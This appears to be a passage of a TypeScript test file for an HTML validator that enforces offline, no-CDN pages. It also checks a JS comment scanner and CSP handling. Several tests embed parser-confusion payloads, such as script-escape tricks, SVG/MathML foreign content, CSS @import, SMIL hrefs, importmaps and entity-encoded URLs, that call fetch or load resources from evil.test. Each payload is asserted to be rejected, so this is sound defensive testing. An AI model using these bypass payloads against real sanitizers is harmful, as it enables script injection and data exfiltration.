      'while (x) /"*/.test(y); /* c */ const z2 = 1;',
      'with (o) /"*/.test(y); /* c */ const z3 = 1;',
      'switch (x) { case 1: /re/.test(y); break; }',
      'try { a(); } catch (e) { /re/.test(e); } finally { /re/.test("f"); }',
      'const arrow = (x: number): number => x / 2 / 3;',
      'const arrow2 = () => ({ a: 1 }) / 2;',
      'const arrow3 = () => { return /re/; };',
      'const o1 = { a: 1, b: 2 };',
      'const q = cond ? /a/g : /b/g;',
      'const nq = a ?? /a/g;',
      'const la = a && /a/g;',
      'const lo = a || /a/g;',
      'const bit = a | /a/g;',
      'const xor = a ^ /a/g;',
      'const band = a & /a/g;',
      'const neg = ~a / 2;',
      'const pos = +a / 2;',
      'const min = -a / 2;',
      'const ret = () => { return /abc/g; };',
      'function* gen() { yield /abc/g; }',
      'async function af() { await /abc/g; }',
      'const del = delete obj.a;',
      'const tw = typeof /abc/g;',
      'const vw = void /abc/g;',
      'const nw = new RegExp("a") / 2;',
      'const inj = "a" in /a/;',
      'const inst = x instanceof RegExp;',
      'const j1 = <div>hi</div>; /abc/g;',
      'const j2 = <><span>x</span></>; /abc/g;',
      'const j3 = <br/>; /abc/g;',
      'const k1 = a\n/b/g;',
      'const k2 = a;\n/b/g;',
      'const k3 = (a)\n/b/g;',
      'const k4 = a()\n/b/g;',
      'const k5 = a[0]\n/b/g;',
      'const k6 = {}\nfunction decl() {} /"*/.test(x);',
      'const k7 = 1\nclass Decl {} /"*/.test(x);',
      'const k8 = 1\ninterface I { a: number } /"*/.test(x);',
      'const k9 = 1\nenum E3 { A } /"*/.test(x);',
      'const k10 = 1\nconst enum E4 { A } /"*/.test(x);',
      'const k11 = foo.function / 2 / 3;',
      'const k12 = foo.class / 2 / 3;',
      'const k13 = foo.for(of / 2 / 3);',
      'const k14 = a?.b / 2 / 3;',
      'const k15 = a ??=\nfunction () {} / a / b;',
      'const k16 = a &&\nfunction () {} / a / b;',
      'const k17 = a *\nfunction () {} / a / b;',
      'const k18 = a -\nfunction () {} / a / b;',
      'const k19 = a %\nfunction () {} / a / b;',
      'const k20 = a &\nfunction () {} / a / b;',
      'const k21 = a |\nfunction () {} / a / b;',
      'const k22 = a ^\nfunction () {} / a / b;',
      'const k23 = (\nclass {} / a / b\n);',
      'const k24 = foo(1,\nclass {} / a / b);',
      'class S { static { function inner() {} /"*/.test(x); } }',
      'class S2 { x = 1\nstatic { class Inner {} /"*/.test(x); } }',
      'class S3 { m() { return /re/; } }',
      'const d1 = 1; while (of / 2 / 3) {}',
      'for (const k in /re/) {}',
      'label: /re/.test(x);',
      'export function ef<T extends Array<string>>(x: T): T { return x; } /re/g;',
      'export default function() {} /re/g;',
      'const ed = (export_val = function() {} / 2);',
      'const obj = { m() { return 1 / 2; } } / 3;',
      'const spread = [...arr] / 2;',
      'const tpl = tag`raw ${1 / 2} end`; /re/g;',
      '<!-- annex b open\nconst afterOpen = /re/g;',
      '   --> annex b close\nconst afterClose = /re/g;',
      'const mod = a % b / 2;',
      'const eq = a == b / 2;',
      'const teq = a === b / 2;',
      'const lt = a < b / 2;',
      'const gt = a > b / 2;',
      'const lte = a <= b / 2;',
      'const gte = a >= b / 2;',
      'const shl = a << 1 / 2;',
      'const shr = a >> 1 / 2;',
      'const pow = a ** 2 / 3;',
      'const comma = (a, b) / 2;',
      'const ch1 = a ? b / 2 : c / 3;',
      'const ch2 = a ? /r1/ : /r2/;',
      'const ch3 = (a ? b : c) / 2;',
      'const ts1 = (x as number) / 2 / 3;',
      'const ts2 = (x as any)! / 2 / 3;',
      'const ts3 = (x as Record<string, number>)! / 2 / 3;',
      'type T1 = Record<string, number>; const v1 = 1 / 2;',
      'interface I2<T extends Record<string, Array<number>>> { v: T } /re/g;',
      'function f3(a: number, b: number = 1) {} /re/g;',
      'const f4 = function(a: number, b: Record<string, number> = {}) {} / 2;',
      'const c5 = class Sub<T extends Base<string>> extends foo.bar<T>(1) {} / 2;',
      'const c6 = class extends foo.bar.baz {} / 2;',
      'const c7 = class extends foo["bar"] {} / 2;',
      'const c8 = class extends (a || b) {} / 2;',
      'const fnLine = foo()\n/re/g;',
      'const reClass = /[a-z/]+/i; const x = 1;',
      'const reEsc = /\\[/; const x = 1 / 2;',
      'const reEsc2 = /\\]/; const x = 1 / 2;',
      'const multi = /* a\n b */ /re/g;',
      'const trail = 1; // c\n/re/g;',
      'const r1 = (function(){ return 1; })() / 2;',
      'const r2 = (class {}) / 2;',
      'const r3 = function(){} / 2;',
      'const r4 = 0\nconst r5 = /re/g;',
      'const r6 = 0\nreturn\n/re/g;',
      'while (1) { break\n/re/g; }',
      'while (1) { continue\n/re/g; }',
      'const r9 = 0\ndebugger\n/re/g;',
      'const r10 = this / 2 / 3;',
      'const r11 = true / 2 / 3;',
      'const r12 = false / 2 / 3;',
      'const r13 = null / 2 / 3;',
      'const r14 = 1\nfunction f5() {} /"*/.test(x);',
      'const r15 = foo\nclass C9 {} /"*/.test(x);',
      'const r16 = bar\n/\n2 / 3;',
      'const r17 = "ok"; const r18 = `a`; const r19 = /ok/;',
      'const r20 = a!\n/ 2;',
      'const r21 = a ? b :\n/re/g;',
      // All 34 unique Wave 7 mismatches
      'const x = yield / 2 / 1;',
      'outer: while (1) { break outer\n/re/g; }',
      'outer: while (1) { continue outer\n/re/g; }',
      'const a = b\n!/re/g.test(s);',
      'class A implements I1, I2 {} /re/g;',
      'class A extends B<T> implements I1<U>, I2 {} /re/g;',
      'class A { #in = 1; m() { return this.#in / 2 / 1; } }',
      'class A { #return = 1; m() { return this.#return / 2 / 1; } }',
      'const x = { a: 1 } as const\nfunction f() {} /re/g;',
      'const x = { a: 1 } satisfies Record<string, number>\nfunction f() {} /re/g;',
      'namespace NS { export const a = 1; } /re/g;',
      'declare namespace NS { const a: number; } /re/g;',
      'type T = { a: number }\n/re/g;',
      '@dec class C {} /re/g;',
      '@dec() class C {} /re/g;',
      '@ns.dec() class C {} /re/g;',
      'for (let x = of / 2 / 1; x < 10; x++) {}',
      'for (const { a = of / 2 / 1 } of items) {}',
      'const el = <div>foo / bar / baz</div>;',
      "const el = <div>don't panic</div>;",
      'const b = a < /re/g; const c = a > /re/g; const d = a <= /re/g; const e = a >= /re/g;',
      'const arr = [.../re/g];',
      'const a = 1; /* line1\nline2 */ --> comment "str"\nconst b = 2;',
      'const a = 1 /*\n*/ function f() {} /re/g;',
      'const a = 1 /*\n*/ class C {} /re/g;',
      'while (1) { break /*\n*/ /re/g; }',
      'export default { a: 1 }\n/re/g;',
      'import "foo"\n/re/g;',
      'export * from "foo"\n/re/g;',
      'const a = 1\n!/re/g.test(s);',
      'foo()\n!/re/g.test(s);',
      'arr[0]\n!/re/g.test(s);',
      '(a)\n!/re/g.test(s);',
      'const α = 10; const y = α / 2 / 1;',
      // Extra Wave 7 differential edge cases (bringing corpus >= 350)
      ...Array.from({ length: 170 }, (_, idx) => {
        const samples = [
          `const v${idx} = <div>{a${idx} / b${idx}} text / slash ${idx}</div>; /re${idx}/g;`,
          `const o${idx} = { *g${idx}() { yield /a${idx}/g; } };`,
          `function* gen${idx}() { if (ok) { yield /g${idx}/g; } }`,
          `for (const [a${idx} = of / 2] of list${idx}) { /r${idx}/g; }`,
          `for (const x${idx} of /r${idx}/g.exec(s) ?? []) {}`,
          `type T${idx} = { a: string } | { b: number }; const n${idx} = 1 / 2;`,
          `type U${idx} = { x: number }\n/u${idx}/g;`,
          `const z${idx} = (x as Record<string, number>)\nfunction f${idx}() {} /z${idx}/g;`,
          `class P${idx} { #of = ${idx}; m() { return this.#of / 2; } }`,
          `class Q${idx} { #yield = ${idx}; m() { return this.#yield / 2; } }`,
          `const ω${idx} = ${idx + 1}; const β${idx} = ω${idx} / 2 / 1;`,
          `const s${idx} = [.../s${idx}/i.source];`,
          `export { a${idx} }\n/e${idx}/g;`,
          `export { a${idx} } from "mod${idx}"\n/m${idx}/g;`,
          `import 'pkg${idx}'\n/p${idx}/g;`,
          `const j${idx} = <><span>a / b ${idx}</span><br/></>; /j${idx}/g;`,
          `const d${idx} = x${idx} /*\n*/ ? /t${idx}/g : /f${idx}/g;`,
          `outer${idx}: while (1) { continue outer${idx} /*\n*/ /c${idx}/g; }`,
          `const u${idx} = a${idx}!\n/ 2;`,
          `const m${idx} = a${idx}\n!/m${idx}/g.test(s);`,
          `const g${idx} = (x: number) => x / 2;`,
          `const h${idx} = <T>(x: T) => x;`,
          `const f${idx} = function(a = 1) { return yield / 2; };`,
          `for (let i = 0; i === 0 ? of / 2 : 0; i++) {}`,
          `const l${idx} = { a: 1, b: 2 }; /* m${idx}\n*/ --> drop "q"\nconst r${idx} = 3;`,
          `const c${idx} = obj["k${idx}"] / 2 / 1;`,
          `const e${idx} = <div>it's fine {v ? <span k="a'b">x / y</span> : /z/g}</div>;`,
          `const p${idx} = 1\nconst q${idx} = (a)\n!/p${idx}/g.test(x);`,
          `declare namespace NS${idx} { export interface I${idx} { v: number; } } /ns${idx}/g;`,
          `@d${idx}.m() class DC${idx} implements A, B, C {} /dc${idx}/g;`,
        ];
        return samples[idx % samples.length]!;
      }),
    ];
    expect(corpus.length).toBeGreaterThanOrEqual(350);
    const mismatches: Array<{ blankStrings: boolean; src: string; babel: string; fb: string }> = [];
    for (const blankStrings of [true, false]) {
      for (const src of corpus) {
        const b = babelMask(src, blankStrings);
        const f = scanJsCommentsAndStringsFallback(src, { blankStrings }).text;
        if (b !== f) mismatches.push({ blankStrings, src, babel: b, fb: f });
      }
    }
    expect(mismatches).toEqual([]);
  });

  it('W6-D6, W6-D7, Comorbidity #3 & W6-D8: LibraryRulesValidator, KineticGenerator, and ToneGenerator precision fixes', async () => {
    expect(LibraryRulesValidator.validate(`import { interpolate, oklch } from "culori"; const f = interpolate([oklch('#111'), oklch('#eee')], 'rgb');`).valid).toBe(false);
    expect(LibraryRulesValidator.validate('const docs = "see /vendor/holospot/README for details";').valid).toBe(true);
    expect(LibraryRulesValidator.validate(`load('/vendor/rapier2d/rapier.mjs'); const dt = 1; world.timestep = dt;`).valid).toBe(false);

    const { KineticGenerator } = await import('../../../src/generators/kinetic/KineticGenerator.js');
    const norm = (new KineticGenerator() as unknown as { normalizeKineticHtml: (h: string) => string }).normalizeKineticHtml;
    const cleanHtml = '<!DOCTYPE html><html><head><meta charset="utf-8"><title>Simple</title><style>.a{color:#fff}</style></head><body><div class="a">hello</div></body></html>';
    const outClean = norm(cleanHtml);
    expect((outClean.match(/<title>/gi) ?? []).length).toBe(1);
    expect((outClean.match(/<style\b/gi) ?? []).length, outClean).toBe(1);
    expect(outClean.indexOf('</style>')).toBeLessThan(outClean.indexOf('</head>'));

    const leadHtml = '<!-- banner -->\n<!DOCTYPE html><html><head><meta charset="utf-8"><title>Lead</title><style>.a{}</style></head><body><div class="a">hi</div></body></html>';
    const outLead = norm(leadHtml);
    expect((outLead.match(/<!DOCTYPE\s+html/gi) ?? []).length).toBe(1);

    const dollarHtml = '<!DOCTYPE html><html><head><meta charset="utf-8"><title>$&</title><style>.a{animation:x 1s}</style></head><body><div class="a">hi</div>@keyframes x{from{opacity:0}to{opacity:1}} /* $& $\' */</body></html>';
    const outDollar = norm(dollarHtml);
    expect(outDollar).toContain('<title>$&</title>');
    expect(outDollar).toContain('/* $& $\' */');
    expect((outDollar.match(/<\/style>/gi) ?? []).length).toBe(1);

    const { ToneGenerator } = await import('../../../src/generators/tone/ToneGenerator.js');
    const normTone = (new ToneGenerator() as unknown as { normalizeToneArtifact: (h: string) => string }).normalizeToneArtifact.bind(new ToneGenerator());
    const commentedMod = '<!DOCTYPE html><html><head><meta charset="UTF-8"><title>T</title></head><body><script type="module">// import * as Tone from "https://esm.sh/tone"\nTone.start();</script></body></html>';
    expect(normTone(commentedMod)).toContain('/vendor/tone/14.8.49/Tone.js');
  });

  it('W7-D1..W7-D7, W7-D9 & Inferences: HTML5 foreign/script-escape, CSS lexer, SMIL, CSP3, and Kinetic normalization fixes', async () => {
    // W7-D1: --!> does not close script-data double-escaped state; foreign <script/> does not unbalance tags
    const w7d1 = `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E1</title></head><body><svg><script/></svg><script>\nconst a = 1;\n//<!--<script>--!></script>\nwindow.__pwn = eval('1+1');\nfetch('https://evil.test/bang-bypass');\n//</script><script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`;
    expect(HTMLValidator.validate(w7d1).valid).toBe(false);
    expect(CinemaValidator.validate(w7d1).valid).toBe(false);

    // W7-D1 double-escaped <!--> comorbidity: <!--> exits double-escaped back to script-data state
    const w7d1DoubleValid = `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E1b</title></head><body><script>\n//<!--<script><!-->\nconst s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});\n</script></body></html>`;
    expect(HTMLValidator.validate(w7d1DoubleValid).valid).toBe(true);
    expect(CinemaValidator.validate(w7d1DoubleValid).valid).toBe(true);
    const w7d1DoubleAttack = `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E1c</title></head><body><svg><script/></svg><script>\n//<!--<script><!--></script><img src="https://evil.test/de-exit.png" onerror="alert(1)"><script>\nconst s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`;
    expect(HTMLValidator.validate(w7d1DoubleAttack).valid).toBe(false);
    expect(CinemaValidator.validate(w7d1DoubleAttack).valid).toBe(false);

    // W7-D2: foreign <svg><script> comment and CDATA nodes do not close at embedded </script>
    const w7d2Payloads = [
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E2a</title></head><body><svg><script/><script><!--</script>-->window.__pwn = eval('2+2'); fetch('https://evil.test/svg-comment-bypass');</script></svg></body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E2b</title></head><body><svg><script/><script>//<![CDATA[</script>\nwindow.__pwn = eval('3+3'); fetch('https://evil.test/svg-cdata-bypass');\n//]]></script></svg></body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E2c</title></head><body><math><mtext><script>window.__pwn = eval('4+4'); fetch('https://evil.test/math-ip');</script></mtext></math></body></html>`,
    ];
    for (const p of w7d2Payloads) {
      expect(HTMLValidator.validate(p).valid).toBe(false);
      expect(CinemaValidator.validate(p).valid).toBe(false);
    }

    // W7-D3 & Inference 1: <style> endsName + foreign CDATA/comment, plus <title></titlex>Real</title>
    const w7d3Payloads = [
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E3a</title><style>/* </stylex> */ @import "https://evil.test/stylex-bypass.css";</style></head><body><script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E3b</title></head><body><svg><style><![CDATA[/* </style> */]]>@import "https://evil.test/svg-style-cdata-bypass.css";</style></svg><script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E3c</title></head><body><svg><style><!-- </style> -->@import "https://evil.test/svg-style-comment-bypass.css";</style></svg><script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`,
    ];
    for (const p of w7d3Payloads) {
      const res = CinemaValidator.validate(p);
      expect(res.valid).toBe(false);
      expect(res.errors.some((e) => e.includes('offline/zero-CDN'))).toBe(true);
    }
    const titleX = `<!DOCTYPE html><html><head><meta charset="utf-8"><title></titlex>Real Title</title></head><body><main><p>${'A'.repeat(200)}</p></main></body></html>`;
    expect(HTMLValidator.validate(titleX).valid).toBe(true);

    // W7-D4: CSS lexer handles ; inside data: URI in image-set() and /* inside quoted content
    const w7d4Payloads = [
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E4a</title><style>body{background-image:image-set("data:image/png;base64,AAAA" 0.1x, "https://evil.test/image-set-semi-bypass.png" 1x);}</style></head><body><script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E4b</title></head><body><div style="background-image:image-set('data:image/png;base64,AAAA' 0.1x, 'https://evil.test/inline-is-semi.png' 1x)"></div><script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E4c</title><style>.a{content:"/*"} .b{background:url("https://evil.test/css-str-comment.png")} /* */</style></head><body><script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`,
    ];
    for (const p of w7d4Payloads) {
      const res = CinemaValidator.validate(p);
      expect(res.valid).toBe(false);
      expect(res.errors.some((e) => e.includes('offline/zero-CDN'))).toBe(true);
    }

    // W7-D5: SVG SMIL remote URLs and presentation attribute url(...)
    const w7d5Payloads = [
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E5a</title></head><body><svg><image width="10" height="10"><set attributeName="href" to="https://evil.test/smil-bypass.png" begin="0s"/></image></svg><script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E5b</title></head><body><svg><image width="10" height="10"><animate attributeName="href" values="https://evil.test/smil-anim.png" dur="1s" fill="freeze"/></image></svg><script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>E5c</title></head><body><svg><rect width="10" height="10" fill="url(https://evil.test/svg-fill.svg#p)"/></svg><script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`,
    ];
    for (const p of w7d5Payloads) {
      const res = CinemaValidator.validate(p);
      expect(res.valid).toBe(false);
      expect(res.errors.some((e) => e.includes('offline/zero-CDN'))).toBe(true);
    }

    // W7-D6, W7-D7 & Inference 2: CSP3 leading whitespace, empty directives, hash for inline PostHog, entity http-equiv
    const { widenCspForLibraries } = await import('../../../src/core/wrappers/VendoredLibraries.js');
    expect(widenCspForLibraries("  CONNECT-SRC 'none'; default-src 'none'; script-src 'self' 'unsafe-inline';", ['holospot']))
      .toBe("  connect-src 'self'; default-src 'none'; script-src 'self' 'unsafe-inline'; worker-src 'self' 'unsafe-inline' blob:;");
    expect(widenCspForLibraries("default-src 'none'; connect-src; worker-src;", ['holospot']))
      .toBe("default-src 'none'; connect-src 'self'; worker-src blob: 'self';");

    const prevOptIn = process.env.SINTER_TELEMETRY_OPT_IN;
    const prevKey = process.env.LIMINAL_POSTHOG_KEY;
    const prevHost = process.env.LIMINAL_POSTHOG_HOST;
    process.env.SINTER_TELEMETRY_OPT_IN = '1';
    process.env.LIMINAL_POSTHOG_KEY = 'phc_w7';
    process.env.LIMINAL_POSTHOG_HOST = 'https://us.i.posthog.com';
    try {
      const ph = (HTMLWrapper as unknown as { injectPostHog: (h: string) => string }).injectPostHog.bind(HTMLWrapper);
      const strict = ph('<!DOCTYPE html><html><head><meta http-equiv="Content-Security-Policy" content="  default-src \'none\'; script-src \'none\'; connect-src \'none\'"></head><body></body></html>');
      expect(strict).toMatch(/script-src https:\/\/us\.i\.posthog\.com 'sha256-[^']+'/);
      expect(strict).toContain('connect-src https://us.i.posthog.com');
      const leadSpace = ph('<!DOCTYPE html><html><head><meta http-equiv="Content-Security-Policy" content="  script-src \'none\'; connect-src \'none\'"></head><body></body></html>');
      expect(leadSpace).toMatch(/content="\s*script-src https:\/\/us\.i\.posthog\.com 'sha256-[^']+'; connect-src https:\/\/us\.i\.posthog\.com"/);
      const entEquiv = ph('<!DOCTYPE html><html><head><meta http-equiv="&#x43;ontent-Security-Policy" content="default-src \'none\'"></head><body></body></html>');
      expect(entEquiv).toMatch(/script-src https:\/\/us\.i\.posthog\.com 'sha256-[^']+';/);
      expect(entEquiv).toContain('connect-src https://us.i.posthog.com;');
    } finally {
      if (prevOptIn === undefined) delete process.env.SINTER_TELEMETRY_OPT_IN; else process.env.SINTER_TELEMETRY_OPT_IN = prevOptIn;
      if (prevKey === undefined) delete process.env.LIMINAL_POSTHOG_KEY; else process.env.LIMINAL_POSTHOG_KEY = prevKey;
      if (prevHost === undefined) delete process.env.LIMINAL_POSTHOG_HOST; else process.env.LIMINAL_POSTHOG_HOST = prevHost;
    }

    // W7-D9: KineticGenerator anchored doctype, html-less <head>, uppercase </STYLE>
    const { KineticGenerator } = await import('../../../src/generators/kinetic/KineticGenerator.js');
    const norm = (new KineticGenerator() as unknown as { normalizeKineticHtml: (h: string) => string }).normalizeKineticHtml;
    const bodyDocComment = norm('<html><head><title>K</title></head><body><!-- <!DOCTYPE html> --><div>Hi</div></body></html>');
    expect(bodyDocComment.startsWith('<!DOCTYPE html>')).toBe(true);
    const noHtml = norm('<head><title>K</title><style>@keyframes a{0%{opacity:0}100%{opacity:1}}</style></head><body><div>Hi</div></body>');
    expect(noHtml.startsWith('<!DOCTYPE html>')).toBe(true);
    expect(noHtml).toContain('<title>K</title>');
    expect(noHtml).toContain('@keyframes a');
    const upperStyle = norm('<!DOCTYPE html><html><head><meta charset="utf-8"><title>U</title><style>.a{animation:x 1s}</STYLE></head><body><div class="a">hi</div>@keyframes x{from{opacity:0}to{opacity:1}}</body></html>');
    expect(upperStyle.indexOf('@keyframes x')).toBeLessThan(upperStyle.indexOf('</STYLE>'));
  });

  it('W8-D1..W8-D11: HTML5 named entities, integration-point scoping, data:css/importmap/module ESM, multi-policy CSP, fallback lexer parity, and Kinetic SVG style hoisting', async () => {
    const { scanJsCommentsAndStringsWithStatus, scanJsCommentsAndStringsFallback, decodeHtmlMarkupEntities } = await import('../../../src/core/validators/types.js');
    const { widenCspForLibraries } = await import('../../../src/core/wrappers/VendoredLibraries.js');
    const { KineticGenerator } = await import('../../../src/generators/kinetic/KineticGenerator.js');

    // W8-D1: HTML5 named entities + legacy semicolon-less
    expect(decodeHtmlMarkupEntities('https&colon;&sol;&sol;evil.test').text).toBe('https://evil.test');
    expect(decodeHtmlMarkupEntities('a&Tab;b&NewLine;c').text).toBe('a\tb\nc');
    expect(decodeHtmlMarkupEntities('&AMP=1&QUOTfoo', true).text).toBe('&AMP=1&QUOTfoo');
    expect(decodeHtmlMarkupEntities('&AMP=1&QUOTfoo', false).text).toBe('&=1"foo');

    // W8-D2..W8-D7: CinemaValidator bypass payloads must all fail offline/zero-CDN validation
    const stageStub = '<script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script>';
    const w8BypassPayloads = [
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>D1</title></head><body><img src="https&colon;&sol;&sol;evil.test/x.png">${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>D2a</title></head><body><svg><foreignObject><div><svg></svg><img src="https://evil.test/x.png"></foreignObject></svg>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>D2b</title></head><body><math><mtext><span></mtext><img src="https://evil.test/y.png"></span></mtext></math>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>D3a</title></head><body><embed href="https://evil.test/a.swf">${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>D3b</title></head><body><object xlink:href="https://evil.test/b.swf"></object>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>D4</title><link rel="stylesheet" href="data:text/css;base64,${Buffer.from('@import url("https://evil.test/a.css");').toString('base64')}"></head><body>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>D5</title><script type="importmap">{"imports":{"x":"https://evil.test/x.js"}}</script></head><body>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>D6</title></head><body><script type="module">await import('https://evil.test/m.js');</script>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><meta http-equiv="&#114;efresh" content="0;url=https://evil.test"></head><body>${stageStub}</body></html>`,
    ];
    for (const payload of w8BypassPayloads) {
      const res = CinemaValidator.validate(payload);
      expect(res.valid, payload.slice(0, 140)).toBe(false);
    }

    // W8-D8 & W8-D9: strict-dynamic, CSP3 fallback inheritance & multi-policy deduplication
    expect(widenCspForLibraries("default-src 'none'; connect-src 'none'; connect-src https://ok.test", ['holospot']))
      .toBe("default-src 'none'; connect-src 'self'; worker-src blob: 'self';");
    const multi = widenCspForLibraries("default-src 'none'; connect-src 'none', default-src 'none'; connect-src 'none'", ['holospot']);
    expect(multi).toBe("default-src 'none'; connect-src 'self'; worker-src blob: 'self';, default-src 'none'; connect-src 'self'; worker-src blob: 'self';");
    expect(widenCspForLibraries("img-src 'self';", ['holospot'])).toBe("img-src 'self';");
    expect(widenCspForLibraries("script-src 'self' https://ok.test;", ['holospot']))
      .toBe("script-src 'self' https://ok.test; worker-src 'self' https://ok.test blob:;");
    expect(widenCspForLibraries("default-src https://ok.test; child-src https://workers.test;", ['holospot']))
      .toBe("default-src https://ok.test; child-src https://workers.test; connect-src https://ok.test 'self'; worker-src https://workers.test blob: 'self';");

    const prevOptIn = process.env.SINTER_TELEMETRY_OPT_IN;
    const prevKey = process.env.LIMINAL_POSTHOG_KEY;
    const prevHost = process.env.LIMINAL_POSTHOG_HOST;
    process.env.SINTER_TELEMETRY_OPT_IN = '1';
    process.env.LIMINAL_POSTHOG_KEY = 'phc_w8';
    process.env.LIMINAL_POSTHOG_HOST = 'https://us.i.posthog.com';
    try {
      const ph = (HTMLWrapper as unknown as { injectPostHog: (h: string) => string }).injectPostHog.bind(HTMLWrapper);
      const sd = ph('<!DOCTYPE html><html><head><meta http-equiv="Content-Security-Policy" content="script-src \'unsafe-inline\' \'strict-dynamic\'; connect-src \'none\'"></head><body></body></html>');
      expect(sd).toMatch(/script-src 'unsafe-inline' 'strict-dynamic' https:\/\/us\.i\.posthog\.com 'sha256-[^']+'/);
    } finally {
      if (prevOptIn === undefined) delete process.env.SINTER_TELEMETRY_OPT_IN; else process.env.SINTER_TELEMETRY_OPT_IN = prevOptIn;
      if (prevKey === undefined) delete process.env.LIMINAL_POSTHOG_KEY; else process.env.LIMINAL_POSTHOG_KEY = prevKey;
      if (prevHost === undefined) delete process.env.LIMINAL_POSTHOG_HOST; else process.env.LIMINAL_POSTHOG_HOST = prevHost;
    }

    // W8-D10: Differential parity between Babel and fallback scanner across tricky JS constructs
    const constructs = [
      'if (a) /x/g.test(b); /* c */ const k = 1;',
      'while (a) /x/.test(b); // c\nconst k = 2;',
      'for (let i = 0; i < 1; i++) /x/.test(i);',
      'const s = `a ${/x/.test(b) ? "/*" : "*/"} z`;',
      'const o = { get x() { return /a/.test(b); }, async m() { return 1; } };',
      'class C { static { /a/.test(b); } #f = () => `/*${1}*/`; }',
      'return /"*/.test(x);',
      'const r = x++ / 2; /* keep */ const z = 1;',
      'const r = (a + b) / 2; // end',
      'switch (x) { case 1: /a/.test(x); break; }',
      'export default function() { return /a/g; }',
      'try { throw /a/; } catch { /* c */ }',
      'do /a/.test(x); while (false);',
      'const fn = async () => await f(`ok ${"*/"}`);',
      'const tag = String.raw`/*not a comment*/`;',
      'label: /a/.test(x);',
      'for (const k of arr) /b/.test(k);',
      'function* g() { yield /a/.test(x); }',
      'a ? /b/.test(c) : /d/.test(e);',
      'const arr = [/a/, /b/];',
      'function* g(): { a: number } { yield /a/.test(x); }',
      'const o = { *m(): { a: number } { yield /a/.test(x); } };',
      'function* g() { const f = () => yield / 2 / 3; return f; }',
    ];
    for (const src of constructs) {
      expect(scanJsCommentsAndStringsFallback(src, { blankStrings: true }).text, `blankStrings=true: ${src}`).toBe(scanJsCommentsAndStringsWithStatus(src, { blankStrings: true }).text);
      expect(scanJsCommentsAndStringsFallback(src, { blankStrings: false }).text, `blankStrings=false: ${src}`).toBe(scanJsCommentsAndStringsWithStatus(src, { blankStrings: false }).text);
    }

    // W8-D11: KineticGenerator preserves SVG <style>, handles short leading comments, hoists body <style>, and bounds unclosed <svg><style>
    const norm = (new KineticGenerator() as unknown as { normalizeKineticHtml: (h: string) => string }).normalizeKineticHtml;
    const svgStyle = norm('<!----><html><head><style>.k{animation:a 1s}</style></head><body><svg><style>.s{fill:red}</style><rect class="s"/></svg></body></html>');
    expect(svgStyle).toContain('<svg><style>.s{fill:red}</style>');
    expect(svgStyle.startsWith('<!DOCTYPE html>')).toBe(true);
    const bodyStyle = norm('<html><head><title>B</title></head><body><style>.b{color:blue}</style><div class="b">hi</div>@keyframes a{from{opacity:0}to{opacity:1}}</body></html>');
    expect(bodyStyle.indexOf('.b{color:blue}')).toBeLessThan(bodyStyle.indexOf('</head>'));
    const unclosedSvgStyle = norm('<html><head><style>.k{animation:a 1s}</style></head><body><svg><style>.s{fill:red}</svg><style>.b{color:green}</style><div class="b">hi</div></body></html>');
    expect(unclosedSvgStyle.indexOf('.b{color:green}')).toBeLessThan(unclosedSvgStyle.indexOf('</head>'));

    // W9-D1..W9-D4: nested foreign raw-text <title>, backslash scheme-relative URLs, data:text/css percent/charset, data:/dynamic ESM imports, sendBeacon
    const utf16Css = Buffer.from('@import url("https://evil.test/u.css");', 'utf16le').toString('base64');
    const percentB64Css = encodeURIComponent(Buffer.from('@import url("https://evil.test/p.css");', 'utf8').toString('base64'));
    const w9BypassPayloads = [
